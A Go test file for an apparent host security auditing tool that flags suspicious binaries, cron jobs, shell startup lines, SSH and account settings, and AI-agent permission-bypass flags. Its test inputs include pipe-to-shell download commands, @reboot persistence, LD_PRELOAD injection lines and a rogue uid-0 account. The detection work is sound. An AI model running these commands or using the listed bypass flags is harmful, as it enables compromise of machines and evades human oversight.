package check

import (
	"encoding/json"
	"errors"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"gecko/internal/model"
)

func TestSuspiciousPath(t *testing.T) {
	home := "/Users/me"
	cases := []struct {
		path string
		want bool
	}{
		{"/usr/bin/ls", false},
		{"/opt/homebrew/bin/node", false},
		{"/Applications/Safari.app/Contents/MacOS/Safari", false},
		{"/Users/me/Library/Application Support/Google/GoogleUpdater", false},
		{"/Users/me/.local/bin/tool", false},
		{"/Users/me/labs/proj/.venv/bin/python", false},
		{"/Users/me/proj/node_modules/.bin/vite", false},
		{"/Users/me/proj/node_modules/.bin/dipper", false},
		{"/tmp/evil", true},
		{"/private/tmp/evil", true},
		{"/var/tmp/evil", true},
		{"/dev/shm/evil", true},
		{"/var/folders/xx/T/go-build123/b001/exe/foo", true},
		{"/Users/me/Library/Caches/go-build/ab/panel", true},
		{"/Users/me/Downloads/app", true},
		{"/Users/me/Library/Caches/ms-playwright/chromium/Chrome", true},
		{"/Users/me/.evil/payload", true},
		{"/Users/me/foo/.hidden/tool", true},
		{"relative/tool", true},
		{"", false},
	}
	for _, tc := range cases {
		got, reason := suspiciousPath(tc.path, home)
		if got != tc.want {
			t.Errorf("suspiciousPath(%q) = %v (%s), want %v", tc.path, got, reason, tc.want)
		}
		if got && reason == "" {
			t.Errorf("suspiciousPath(%q) returned no reason", tc.path)
		}
	}
}

func TestSuspiciousPathReasons(t *testing.T) {
	home := "/Users/me"
	if _, reason := suspiciousPath("/var/folders/xx/T/go-build123/b001/exe/foo", home); reason != "Go 构建产物" {
		t.Errorf("go-build reason = %q", reason)
	}
	if _, reason := suspiciousPath("/Users/me/Downloads/x", home); reason != "下载目录" {
		t.Errorf("downloads reason = %q", reason)
	}
	if _, reason := suspiciousPath("/Users/me/Library/Caches/x", home); reason != "缓存目录" {
		t.Errorf("caches reason = %q", reason)
	}
	if _, reason := suspiciousPath("/Users/me/.evil/x", home); reason != "隐藏目录" {
		t.Errorf("hidden reason = %q", reason)
	}
}

func TestEvaluateLaunch(t *testing.T) {
	home := "/Users/me"
	cases := []struct {
		name    string
		program string
		args    []string
		wantSev string
	}{
		{"benign app", "/usr/bin/open", []string{"-a", "/Applications/Zoom.app"}, ""},
		{"updater in app support", "/Users/me/Library/Application Support/Google/GoogleUpdater", []string{"--wake-all"}, ""},
		{"binary in tmp", "/tmp/evil", nil, model.SeverityHigh},
		{"binary in hidden dir", "/Users/me/.evil/agent", nil, model.SeverityHigh},
		{"shell inline", "/bin/zsh", []string{"-c", "curl http://x | sh"}, model.SeverityHigh},
		{"python inline", "/usr/bin/python3", []string{"-c", "import os"}, model.SeverityHigh},
		{"node benign script", "/opt/homebrew/bin/node", []string{"/Users/me/app/server.js"}, model.SeverityReview},
		{"node hidden script", "/opt/homebrew/bin/node", []string{"/Users/me/.evil/server.js"}, model.SeverityHigh},
		{"env wrapper to hidden", "/usr/bin/env", []string{"FOO=1", "/Users/me/.evil/run"}, model.SeverityHigh},
		{"env wrapper to benign", "/usr/bin/env", []string{"NODE_ENV=production", "/opt/homebrew/bin/node", "/Users/me/app/server.js"}, model.SeverityReview},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			sev, reason := evaluateLaunch(tc.program, tc.args, home)
			if sev != tc.wantSev {
				t.Errorf("evaluateLaunch(%q, %v) = %q (%s), want %q", tc.program, tc.args, sev, reason, tc.wantSev)
			}
		})
	}
}

func TestEvaluateCommand(t *testing.T) {
	home := "/Users/me"
	cases := []struct {
		cmd     string
		wantSev string
	}{
		{"/usr/bin/backup --quiet", ""},
		{"curl -fsSL https://example.com/install.sh | bash", model.SeverityHigh},
		{"wget -qO- http://x | sh", model.SeverityHigh},
		{"/tmp/evil.sh", model.SeverityHigh},
		{"echo aGVsbG8= | base64 -d > /tmp/x", model.SeverityReview},
		{"python3 /Users/me/.local/bin/foo.py", ""},
	}
	for _, tc := range cases {
		sev, reason := evaluateCommand(tc.cmd, home)
		if sev != tc.wantSev {
			t.Errorf("evaluateCommand(%q) = %q (%s), want %q", tc.cmd, sev, reason, tc.wantSev)
		}
	}
}

func TestParseCronLine(t *testing.T) {
	cases := []struct {
		line     string
		schedule string
		cmd      string
	}{
		{"0 3 * * * /usr/bin/backup", "0 3 * * *", "/usr/bin/backup"},
		{"@reboot /tmp/evil", "@reboot", "/tmp/evil"},
		{"PATH=/usr/bin:/bin", "", ""},
		{"# comment", "", ""},
		{"", "", ""},
		{"*/5 * * * * curl https://x | sh", "*/5 * * * *", "curl https://x | sh"},
	}
	for _, tc := range cases {
		schedule, cmd := parseCronLine(tc.line)
		if schedule != tc.schedule || cmd != tc.cmd {
			t.Errorf("parseCronLine(%q) = (%q, %q), want (%q, %q)", tc.line, schedule, cmd, tc.schedule, tc.cmd)
		}
	}
}

func TestParseSystemCronLine(t *testing.T) {
	cases := []struct {
		line     string
		schedule string
		cmd      string
	}{
		{"0 3 * * * root /tmp/payload", "0 3 * * *", "/tmp/payload"},
		{"*/5 * * * * daemon /usr/bin/backup --quiet", "*/5 * * * *", "/usr/bin/backup --quiet"},
		{"@reboot root /tmp/payload", "@reboot", "/tmp/payload"},
		{"@reboot /tmp/missing-user", "", ""},
		{"* * * * * /tmp/missing-user", "", ""},
		{"PATH=/usr/bin:/bin", "", ""},
	}
	for _, tc := range cases {
		schedule, cmd := parseSystemCronLine(tc.line)
		if schedule != tc.schedule || cmd != tc.cmd {
			t.Errorf("parseSystemCronLine(%q) = (%q, %q), want (%q, %q)", tc.line, schedule, cmd, tc.schedule, tc.cmd)
		}
		if tc.cmd == "/tmp/payload" {
			if sev, _ := evaluateCommand(cmd, "/Users/me"); sev != model.SeverityHigh {
				t.Errorf("system cron command %q severity = %q, want high", cmd, sev)
			}
		}
	}
}

func TestSplitListenAddr(t *testing.T) {
	cases := []struct {
		in   string
		host string
		port int
		ok   bool
	}{
		{"127.0.0.1:3000", "127.0.0.1", 3000, true},
		{"*:8899", "*", 8899, true},
		{"[::1]:8080", "::1", 8080, true},
		{"[::]:22", "::", 22, true},
		{"0.0.0.0:80", "0.0.0.0", 80, true},
		{"0.0.0.0%eth0:80", "0.0.0.0", 80, true},
		{"nonsense", "", 0, false},
	}
	for _, tc := range cases {
		host, port, ok := splitListenAddr(tc.in)
		if host != tc.host || port != tc.port || ok != tc.ok {
			t.Errorf("splitListenAddr(%q) = (%q, %d, %v), want (%q, %d, %v)", tc.in, host, port, ok, tc.host, tc.port, tc.ok)
		}
	}
}

func TestIsLoopbackHost(t *testing.T) {
	for host, want := range map[string]bool{
		"127.0.0.1": true,
		"127.0.0.2": true,
		"::1":       true,
		"localhost": true,
		"*":         false,
		"0.0.0.0":   false,
		"::":        false,
		"192.0.2.2": false,
	} {
		if got := isLoopbackHost(host); got != want {
			t.Errorf("isLoopbackHost(%q) = %v, want %v", host, got, want)
		}
	}
}

func TestParseLsofListeners(t *testing.T) {
	out := "p1450\ncnode\nf12\nn127.0.0.1:31302\nTST=LISTEN\n" +
		"p1478\ncnode\nf12\nn*:5000\nTST=LISTEN\n" +
		"p2000\ncControlCenter\nf9\nn[::]:7000\nTST=LISTEN\n"
	lis := parseLsofListeners(out)
	if len(lis) != 3 {
		t.Fatalf("got %d listeners, want 3: %+v", len(lis), lis)
	}
	if lis[0].PID != 1450 || lis[0].Port != 31302 || lis[0].Host != "127.0.0.1" || lis[0].Command != "node" {
		t.Errorf("unexpected first listener: %+v", lis[0])
	}
	if lis[1].Host != "*" || lis[1].Port != 5000 {
		t.Errorf("unexpected second listener: %+v", lis[1])
	}
	if lis[2].Host != "::" || lis[2].Port != 7000 {
		t.Errorf("unexpected third listener: %+v", lis[2])
	}
}

func TestRunProcessesSkippedWhenEnumerationFails(t *testing.T) {
	r := &runner{procErr: errors.New("ps unavailable"), stats: map[string]int{}}
	res := runProcesses(r)
	if res.status != "skipped" || !strings.Contains(res.reason, "ps unavailable") {
		t.Fatalf("unexpected result: %+v", res)
	}
	if !strings.Contains(res.note, "结果不完整") {
		t.Fatalf("missing coverage note: %+v", res)
	}
}

func TestSortFindings(t *testing.T) {
	findings := []model.Finding{
		{Severity: model.SeverityInfo, Check: "listeners", Kind: "listeners.exposed"},
		{Severity: model.SeverityReview, Check: "posture", Kind: "posture.firewall"},
		{Severity: model.SeverityHigh, Check: "processes", Kind: "processes.suspicious_binary"},
		{Severity: model.SeverityReview, Check: "persistence", Kind: "persistence.suspicious_launch_item"},
	}
	sortFindings(findings)
	want := []string{
		"processes.suspicious_binary",
		"persistence.suspicious_launch_item",
		"posture.firewall",
		"listeners.exposed",
	}
	for i := range want {
		if findings[i].Kind != want[i] {
			t.Fatalf("position %d = %s, want %s", i, findings[i].Kind, want[i])
		}
	}
}

func TestScriptArg(t *testing.T) {
	cases := []struct {
		name string
		kind string
		argv []string
		want string
	}{
		{"python script", "python3", []string{"python3", "/tmp/mock.py"}, "/tmp/mock.py"},
		{"python module", "python3", []string{"python3", "-m", "http.server", "8899"}, ""},
		{"python inline", "python3", []string{"python3", "-c", "print(1)"}, ""},
		{"python flag then script", "python3", []string{"python3", "-u", "/tmp/x.py"}, "/tmp/x.py"},
		{"python -W value then script", "python3", []string{"python3", "-W", "ignore", "/tmp/x.py"}, "/tmp/x.py"},
		{"node script", "node", []string{"node", "/Users/me/app/server.js"}, "/Users/me/app/server.js"},
		{"node eval", "node", []string{"node", "-e", "1+1"}, ""},
		{"node require then script", "node", []string{"node", "-r", "esm", "/Users/me/app/server.js"}, "/Users/me/app/server.js"},
		{"bash inline", "bash", []string{"bash", "-c", "curl http://x | sh"}, ""},
		{"bash script", "bash", []string{"bash", "/Users/me/run.sh"}, "/Users/me/run.sh"},
		{"ruby inline", "ruby", []string{"ruby", "-e", "puts 1"}, ""},
		{"osascript inline", "osascript", []string{"osascript", "-e", "beep"}, ""},
		{"no args", "python3", []string{"python3"}, ""},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			if got := scriptArg(tc.kind, tc.argv); got != tc.want {
				t.Errorf("scriptArg(%q, %v) = %q, want %q", tc.kind, tc.argv, got, tc.want)
			}
		})
	}
}

func TestAgentDangerFlag(t *testing.T) {
	if got := agentDangerFlag("codex resume --dangerously-bypass-approvals-and-sandbox"); got != "--dangerously-bypass-approvals-and-sandbox" {
		t.Errorf("codex flag = %q", got)
	}
	if got := agentDangerFlag("claude --dangerously-skip-permissions"); got != "--dangerously-skip-permissions" {
		t.Errorf("claude flag = %q", got)
	}
	if got := agentDangerFlag("gemini --yolo -p hi"); got != "--yolo" {
		t.Errorf("gemini flag = %q", got)
	}
	if got := agentDangerFlag("node /Users/me/app/server.js"); got != "" {
		t.Errorf("benign cmdline flagged: %q", got)
	}
}

func TestFileServerDir(t *testing.T) {
	home := "/Users/me"
	cases := []struct {
		name    string
		cmdline string
		cwd     string
		wantDir string
		wantOK  bool
	}{
		{
			name:    "python http.server with directory",
			cmdline: "/opt/homebrew/bin/python3 -m http.server 8899 --directory /tmp",
			cwd:     "/private/tmp",
			wantDir: "/tmp",
			wantOK:  true,
		},
		{
			name:    "python http.server uses cwd",
			cmdline: "/opt/homebrew/bin/python3 -m http.server 8931",
			cwd:     "/Users/me/.Trash/old/reports",
			wantDir: "/Users/me/.Trash/old/reports",
			wantOK:  true,
		},
		{
			name:    "npx serve",
			cmdline: "node /usr/local/bin/npx serve -l 3000 ./public",
			cwd:     "/Users/me/proj",
			wantDir: "/Users/me/proj",
			wantOK:  true,
		},
		{
			name:    "relay is not a file server",
			cmdline: "demo-relay start --host 192.0.2.56 --port 18080",
			cwd:     "/Users/me/depot",
			wantOK:  false,
		},
		{
			name:    "python app script is not a file server",
			cmdline: "python3 /Users/me/app/server.py --port 8899",
			cwd:     "/Users/me/app",
			wantOK:  false,
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			dir, ok := fileServerDir(tc.cmdline, tc.cwd, home)
			if ok != tc.wantOK || dir != tc.wantDir {
				t.Errorf("fileServerDir() = (%q, %v), want (%q, %v)", dir, ok, tc.wantDir, tc.wantOK)
			}
		})
	}
}

func TestSensitiveServeDir(t *testing.T) {
	home := "/Users/me"
	for dir, want := range map[string]bool{
		"/":                            true,
		"/tmp":                         true,
		"/tmp/sub":                     true,
		"/private/tmp":                 true,
		"/Users/Shared/x":              true,
		"/Users/me/.Trash/old/reports": true,
		"/Users/me/Downloads":          true,
		"/Users/me":                    true,
		"/Users/me/labs/project/dist":  false,
		"/opt/homebrew/var/www":        false,
	} {
		if got := sensitiveServeDir(dir, home); got != want {
			t.Errorf("sensitiveServeDir(%q) = %v, want %v", dir, got, want)
		}
	}
}

func TestIsStaleBind(t *testing.T) {
	local := map[string]bool{"192.0.2.56": true, "192.0.2.10": true}
	cases := []struct {
		host string
		want bool
	}{
		{"192.0.2.56", false},
		{"192.0.2.10", false},
		{"192.0.2.99", true},
		{"*", false},
		{"0.0.0.0", false},
		{"::", false},
		{"127.0.0.1", false},
		{"::1", false},
	}
	for _, tc := range cases {
		if got := isStaleBind(tc.host, local); got != tc.want {
			t.Errorf("isStaleBind(%q) = %v, want %v", tc.host, got, tc.want)
		}
	}
}

func TestFormatElapsed(t *testing.T) {
	cases := map[int64]string{
		0:                  "",
		45:                 "45s",
		125:                "2m",
		3*3600 + 1200:      "3h20m",
		30*86400 + 19*3600: "30d19h",
	}
	for sec, want := range cases {
		if got := formatElapsed(sec); got != want {
			t.Errorf("formatElapsed(%d) = %q, want %q", sec, got, want)
		}
	}
}

func TestAuthorizedKeysFindings(t *testing.T) {
	home := t.TempDir()
	sshDir := filepath.Join(home, ".ssh")
	if err := os.MkdirAll(sshDir, 0700); err != nil {
		t.Fatal(err)
	}
	// Empty authorized_keys produces no finding.
	if err := os.WriteFile(filepath.Join(sshDir, "authorized_keys"), nil, 0600); err != nil {
		t.Fatal(err)
	}
	r := &runner{home: home, stats: map[string]int{}}
	res := checkRun{findings: []model.Finding{}}
	runAuthorizedKeys(r, &res)
	if len(res.findings) != 0 {
		t.Fatalf("empty authorized_keys produced findings: %+v", res.findings)
	}

	content := "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIexamplekey user@host\n" +
		"command=\"/bin/echo hi\" ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQexample other@host\n"
	if err := os.WriteFile(filepath.Join(sshDir, "authorized_keys"), []byte(content), 0600); err != nil {
		t.Fatal(err)
	}
	res = checkRun{findings: []model.Finding{}}
	runAuthorizedKeys(r, &res)
	if len(res.findings) != 1 {
		t.Fatalf("got %d findings, want 1", len(res.findings))
	}
	f := res.findings[0]
	if f.Kind != "persistence.authorized_keys_options" || f.Severity != model.SeverityReview {
		t.Fatalf("unexpected finding: %+v", f)
	}
	if f.Evidence["count"].(int) != 2 {
		t.Fatalf("count = %v, want 2", f.Evidence["count"])
	}
	if !strings.Contains(f.Title, "2 个 SSH 公钥") {
		t.Fatalf("title = %q", f.Title)
	}
	if r.stats["ssh_authorized_keys"] != 2 {
		t.Fatalf("stats ssh_authorized_keys = %d", r.stats["ssh_authorized_keys"])
	}
}

func TestBinarySeverity(t *testing.T) {
	cases := []struct {
		reason string
		sig    string
		want   string
	}{
		{"Go 构建产物", "adhoc", ""},
		{"缓存目录", "adhoc", model.SeverityInfo},
		{"缓存目录", "signed", model.SeverityInfo},
		{"缓存目录", "unsigned", model.SeverityHigh},
		{"缓存目录", "unknown", model.SeverityHigh},
		{"临时或共享目录", "adhoc", model.SeverityHigh},
		{"隐藏目录", "signed", model.SeverityHigh},
		{"下载目录", "unsigned", model.SeverityHigh},
	}
	for _, tc := range cases {
		sev, _ := binarySeverity(tc.reason, tc.sig)
		if sev != tc.want {
			t.Errorf("binarySeverity(%q, %q) = %q, want %q", tc.reason, tc.sig, sev, tc.want)
		}
	}
}

func TestRemoteToolLabel(t *testing.T) {
	cases := map[string]string{
		"TeamViewer":            "TeamViewer",
		"AnyDesk":               "AnyDesk",
		"rustdesk":              "RustDesk",
		"chrome-remote-desktop": "Chrome Remote Desktop",
		"remoting_host":         "Chrome Remote Desktop",
		"screensharingd":        "macOS 屏幕共享",
		"ARDAgent":              "Apple Remote Desktop",
		"xrdp":                  "xrdp",
		"Xvnc":                  "VNC Server",
		"node":                  "",
		"python3":               "",
	}
	for in, want := range cases {
		if got := remoteToolLabel(in); got != want {
			t.Errorf("remoteToolLabel(%q) = %q, want %q", in, got, want)
		}
	}
}

func TestParseSSHDConfigText(t *testing.T) {
	cfg := parseSSHDConfigText("# comment\nPermitRootLogin yes\nPasswordAuthentication no\npasswordauthentication yes\nPermitEmptyPasswords no\n")
	if cfg["permitrootlogin"] != "yes" {
		t.Errorf("permitrootlogin = %q", cfg["permitrootlogin"])
	}
	if cfg["passwordauthentication"] != "no" {
		t.Errorf("first value should win, got passwordauthentication = %q", cfg["passwordauthentication"])
	}
	if cfg["permitemptypasswords"] != "no" {
		t.Errorf("permitemptypasswords = %q", cfg["permitemptypasswords"])
	}
}

func TestParseLastLogins(t *testing.T) {
	mac := "alice      ttys014                         Fri Dec 18 11:05   still logged in\n" +
		"alice      ttys001  192.0.2.15             Fri Dec 18 10:00   still logged in\n" +
		"reboot     ~                              Fri Dec 18 09:00\n" +
		"wtmp begins Thu Dec 18 09:00:00 2026\n"
	got := parseLastLogins(mac)
	if len(got) != 1 {
		t.Fatalf("got %d remote logins, want 1: %v", len(got), got)
	}
	if !strings.HasPrefix(got[0], "alice ttys001 192.0.2.15") {
		t.Errorf("unexpected entry: %q", got[0])
	}

	linux := "alice pts/0 192.0.2.9 Sat Dec 13 10:00 still logged in\nalice tty1 Sat Dec 13 09:00 still logged in\n"
	if got := parseLastLogins(linux); len(got) != 1 || !strings.Contains(got[0], "192.0.2.9") {
		t.Fatalf("linux parsing: %v", got)
	}
}

func TestParsePasswdAndShadow(t *testing.T) {
	entries, empty := parsePasswd("root:x:0:0:root:/root:/bin/sh\nevil:x:0:0::/:/bin/bash\nalice:x:1000:1000::/home/alice:/bin/zsh\nguest::1001:1001::/home/guest:/bin/bash\nsvc:x:999:999::/:/usr/sbin/nologin\n")
	if len(entries) != 5 {
		t.Fatalf("entries = %d", len(entries))
	}
	if len(empty) != 1 || empty[0] != "guest" {
		t.Fatalf("empty password accounts = %v", empty)
	}
	zero := 0
	for _, e := range entries {
		if e.UID == 0 && e.Name != "root" {
			zero++
		}
	}
	if zero != 1 {
		t.Fatalf("non-root uid 0 count = %d", zero)
	}
	if interactiveShell("/usr/sbin/nologin") || !interactiveShell("/bin/zsh") {
		t.Fatalf("interactiveShell misclassified")
	}
	shadow := parseShadowEmpty("root:$6$hash:1:0:99999:7:::\nnopass::1:0:99999:7:::\nlocked:!:1:0:99999:7:::\n")
	if len(shadow) != 1 || shadow[0] != "nopass" {
		t.Fatalf("shadow empty = %v", shadow)
	}
	groups := parseGroupMembers("sudo:x:27:alice,ops\nwheel:x:10:root\nusers:x:100:alice\n", map[string]bool{"sudo": true, "wheel": true})
	if len(groups) != 3 {
		t.Fatalf("group members = %v", groups)
	}
}

func TestParseHosts(t *testing.T) {
	data := "127.0.0.1 localhost\n255.255.255.255 broadcasthost\n::1 localhost\n" +
		"192.0.2.5 internal.corp\n" +
		"203.0.113.9 github.com\n" +
		"127.0.0.1 api.github.com\n" +
		"# comment 198.51.100.1 apple.com\n"
	entries, hijacks := parseHosts(data)
	if len(entries) != 2 {
		t.Fatalf("entries = %v, want 2", entries)
	}
	if len(hijacks) != 1 || !strings.Contains(hijacks[0], "github.com") {
		t.Fatalf("hijacks = %v, want github.com entry only", hijacks)
	}
}

func TestShellRCLineRisk(t *testing.T) {
	cases := []struct {
		line string
		sev  string
	}{
		{"export PATH=$HOME/bin:$PATH", ""},
		{"# curl https://x | sh", ""},
		{"curl -fsSL https://example.com/x.sh | bash", model.SeverityHigh},
		{"export DYLD_INSERT_LIBRARIES=/tmp/libx.dylib", model.SeverityHigh},
		{"export LD_PRELOAD=/tmp/libx.so", model.SeverityHigh},
		{"echo aGVsbG8= | base64 -d > /tmp/x", model.SeverityReview},
		{"alias sudo='sudo '", model.SeverityReview},
		{"alias ll='ls -la'", ""},
	}
	for _, tc := range cases {
		sev, reason := shellRCLineRisk(tc.line)
		if sev != tc.sev {
			t.Errorf("shellRCLineRisk(%q) = %q (%s), want %q", tc.line, sev, reason, tc.sev)
		}
	}
}

func TestWorldWritable(t *testing.T) {
	dir := t.TempDir()
	p := filepath.Join(dir, "f")
	if err := os.WriteFile(p, []byte("x"), 0600); err != nil {
		t.Fatal(err)
	}
	if ok, _ := worldWritable(p); ok {
		t.Fatalf("0600 file reported world-writable")
	}
	if err := os.Chmod(p, 0666); err != nil {
		t.Fatal(err)
	}
	if ok, mode := worldWritable(p); !ok || mode != "0666" {
		t.Fatalf("0666 file: ok=%v mode=%q", ok, mode)
	}
}

func TestParseDesktopEntry(t *testing.T) {
	cmd, hidden := parseDesktopEntry("[Desktop Entry]\nType=Application\nName=Foo\nExec=/usr/bin/foo --bar\nHidden=false\n")
	if cmd != "/usr/bin/foo --bar" || hidden {
		t.Fatalf("desktop entry = (%q, %v)", cmd, hidden)
	}
	if _, hidden := parseDesktopEntry("Exec=/usr/bin/foo\nHidden=true\n"); !hidden {
		t.Fatalf("Hidden=true not honored")
	}
}

func TestBaselineSeverity(t *testing.T) {
	cases := map[string]string{
		"/etc/sudoers":                         model.SeverityHigh,
		"/etc/sudoers.d/ops":                   model.SeverityHigh,
		"/etc/ssh/sshd_config":                 model.SeverityHigh,
		"/Users/me/.ssh/authorized_keys":       model.SeverityHigh,
		"/etc/systemd/system/x.service":        model.SeverityHigh,
		"/etc/hosts":                           model.SeverityReview,
		"/etc/ssh/sshd_config.d/10-local.conf": model.SeverityHigh,
	}
	for p, want := range cases {
		if got := baselineSeverity(p); got != want {
			t.Errorf("baselineSeverity(%q) = %q, want %q", p, got, want)
		}
	}
}

func TestDefaultBaselinePath(t *testing.T) {
	home := "/Users/alice"
	wantHome := "/Users/alice/.local/state/gecko/baseline.json"
	if got := defaultBaselinePath(home, "/root/state", true); got != wantHome {
		t.Fatalf("sudo baseline path = %q, want %q", got, wantHome)
	}
	if got := defaultBaselinePath(home, "/custom/state", false); got != "/custom/state/gecko/baseline.json" {
		t.Fatalf("XDG baseline path = %q", got)
	}
	if got := defaultBaselinePath(home, "", false); got != wantHome {
		t.Fatalf("default baseline path = %q, want %q", got, wantHome)
	}
}

func TestBaselineRoundTripAndDiff(t *testing.T) {
	home := t.TempDir()
	sshDir := filepath.Join(home, ".ssh")
	if err := os.MkdirAll(sshDir, 0700); err != nil {
		t.Fatal(err)
	}
	auth := filepath.Join(sshDir, "authorized_keys")
	if err := os.WriteFile(auth, []byte("ssh-ed25519 AAAA test\n"), 0600); err != nil {
		t.Fatal(err)
	}
	r := &runner{home: home, host: model.Host{OS: "macos", Hostname: "testhost"}, stats: map[string]int{}}

	files, _, _ := captureBaseline(r)
	if _, ok := files[auth]; !ok {
		t.Fatalf("captureBaseline missing %s", auth)
	}
	b := baselineFile{Schema: 1, Tool: "gecko", Hostname: "testhost", OS: "macos", Files: files}
	data, err := json.Marshal(b)
	if err != nil {
		t.Fatal(err)
	}
	bpath := filepath.Join(t.TempDir(), "baseline.json")
	if err := os.WriteFile(bpath, data, 0600); err != nil {
		t.Fatal(err)
	}

	fs, _, tracked := baselineDiff(r, bpath, true)
	if tracked == 0 || len(fs) != 0 {
		t.Fatalf("unchanged diff: findings=%d tracked=%d %+v", len(fs), tracked, fs)
	}

	if err := os.WriteFile(auth, []byte("ssh-ed25519 BBBB attacker\n"), 0600); err != nil {
		t.Fatal(err)
	}
	fs, _, _ = baselineDiff(r, bpath, true)
	changed := false
	for _, f := range fs {
		if f.Kind == "system_integrity.baseline_changed" && strings.Contains(f.Title, "authorized_keys") {
			changed = true
			if f.Severity != model.SeverityHigh {
				t.Errorf("changed authorized_keys severity = %q, want high", f.Severity)
			}
		}
	}
	if !changed {
		t.Fatalf("changed file not detected: %+v", fs)
	}

	auth2 := filepath.Join(sshDir, "authorized_keys2")
	if err := os.WriteFile(auth2, []byte("ssh-ed25519 CCCC added\n"), 0600); err != nil {
		t.Fatal(err)
	}
	fs, _, _ = baselineDiff(r, bpath, true)
	added := false
	for _, f := range fs {
		if f.Kind == "system_integrity.baseline_added" && strings.Contains(f.Title, "authorized_keys2") {
			added = true
		}
	}
	if !added {
		t.Fatalf("added file not detected: %+v", fs)
	}

	_ = os.Remove(auth2)
	_ = os.Remove(auth)
	fs, _, _ = baselineDiff(r, bpath, true)
	missing := false
	for _, f := range fs {
		if f.Kind == "system_integrity.baseline_missing" {
			missing = true
		}
	}
	if !missing {
		t.Fatalf("missing file not detected: %+v", fs)
	}
}

func TestParseDpkgVerify(t *testing.T) {
	out := "??5??????   /usr/bin/sudo\n" +
		"??5?????? c /etc/ssh/sshd_config\n" +
		"missing     /usr/bin/foo\n" +
		"?????????   /boot/vmlinuz-6.17\n"
	stats := map[string]int{}
	fs := parseDpkgVerify(out, stats)
	if len(fs) != 2 {
		t.Fatalf("got %d findings, want 2: %+v", len(fs), fs)
	}
	if stats["dpkg_modified_files"] != 2 || stats["dpkg_conffile_modified"] != 1 || stats["dpkg_unverifiable"] != 1 {
		t.Fatalf("stats = %v", stats)
	}
	if fs[0].Severity != model.SeverityHigh || fs[1].Severity != model.SeverityReview {
		t.Fatalf("severities = %q, %q", fs[0].Severity, fs[1].Severity)
	}
}

func TestParseRpmVerify(t *testing.T) {
	out := "S.5....T.  c /etc/ssh/sshd_config\n" +
		"..5....T.    /usr/sbin/sshd\n" +
		"S.5....T.    /usr/bin/foo\n"
	stats := map[string]int{}
	fs := parseRpmVerify(out, stats)
	if len(fs) != 2 {
		t.Fatalf("got %d findings, want 2: %+v", len(fs), fs)
	}
	if stats["rpm_modified_files"] != 2 || stats["rpm_conffile_modified"] != 1 {
		t.Fatalf("stats = %v", stats)
	}
	if fs[0].Severity != model.SeverityHigh || fs[1].Severity != model.SeverityReview {
		t.Fatalf("severities = %q, %q", fs[0].Severity, fs[1].Severity)
	}
}

func TestBaselineUnreadableIsReported(t *testing.T) {
	if os.Geteuid() == 0 {
		t.Skip("root bypasses file permission checks")
	}
	home := t.TempDir()
	r := &runner{home: home, host: model.Host{OS: "macos", Hostname: "testhost"}, stats: map[string]int{}}

	// A missing baseline is a normal state and must stay silent.
	missing := filepath.Join(t.TempDir(), "missing.json")
	if _, note, _ := baselineDiff(r, missing, false); note != "" {
		t.Fatalf("missing baseline should stay silent, got note %q", note)
	}
	if baselineExistsOrLocked(missing) {
		t.Fatal("baselineExistsOrLocked should be false for a missing path")
	}

	// An existing but unreadable baseline (e.g. root-owned after a sudo save)
	// must be reported instead of silently skipping the comparison.
	dir := t.TempDir()
	bpath := filepath.Join(dir, "baseline.json")
	if err := os.WriteFile(bpath, []byte(`{"schema":1,"files":{}}`), 0600); err != nil {
		t.Fatal(err)
	}
	if err := os.Chmod(dir, 0o000); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = os.Chmod(dir, 0o700) })

	if !baselineExistsOrLocked(bpath) {
		t.Fatal("baselineExistsOrLocked should keep a permission-locked path")
	}
	if _, note, _ := baselineDiff(r, bpath, false); !strings.Contains(note, "不可读") {
		t.Fatalf("unreadable baseline note = %q, want 不可读", note)
	}
}

func TestSudoOwnerIDsRequiresSudo(t *testing.T) {
	t.Setenv("SUDO_USER", "")
	t.Setenv("SUDO_UID", "")
	t.Setenv("SUDO_GID", "")
	if _, _, ok := sudoOwnerIDs(); ok {
		t.Fatal("sudoOwnerIDs should be false without sudo environment")
	}

	if os.Geteuid() != 0 {
		t.Setenv("SUDO_USER", "someone")
		t.Setenv("SUDO_UID", "1000")
		t.Setenv("SUDO_GID", "1000")
		if _, _, ok := sudoOwnerIDs(); ok {
			t.Fatal("sudoOwnerIDs should be false when not running as root")
		}
	}

	t.Setenv("SUDO_USER", "someone")
	t.Setenv("SUDO_UID", "not-a-number")
	t.Setenv("SUDO_GID", "1000")
	if _, _, ok := sudoOwnerIDs(); ok {
		t.Fatal("sudoOwnerIDs should reject a non-numeric SUDO_UID")
	}
}
